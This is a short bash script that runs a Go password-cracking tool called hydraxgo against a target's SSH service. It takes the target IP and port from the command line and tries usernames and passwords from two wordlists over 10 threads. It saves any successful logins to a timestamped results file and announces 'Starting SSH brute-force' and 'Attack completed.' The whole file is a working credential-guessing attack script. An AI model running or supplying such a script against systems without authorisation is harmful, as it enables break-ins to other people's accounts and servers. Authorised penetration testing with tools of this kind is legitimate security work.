#!/bin/bash

# Quick SSH brute-force test script
# Usage: ./quick-ssh-test.sh <target_ip>

if [ $# -eq 0 ]; then
    echo "Usage: $0 <target_ip> [port]"
    echo "Example: $0 192.168.1.100"
    echo "Example: $0 192.168.1.100 2222"
    exit 1
fi

TARGET=$1
PORT=${2:-22}

echo "🚀 Starting SSH brute-force against $TARGET:$PORT"
echo "📁 Using example wordlists..."

# Check if hydraxgo exists
if [ ! -f "../hydraxgo" ]; then
    echo "❌ hydraxgo binary not found. Please build it first:"
    echo "   cd .. && go build -o hydraxgo ."
    exit 1
fi

# Run the attack
../hydraxgo -t $TARGET -s $PORT -m ssh \
    -L ssh-usernames.txt \
    -P common-passwords.txt \
    -T 10 -w 15s -v \
    -o ssh_results_$(date +%Y%m%d_%H%M%S).txt

echo "✅ Attack completed. Check the results file for successful logins."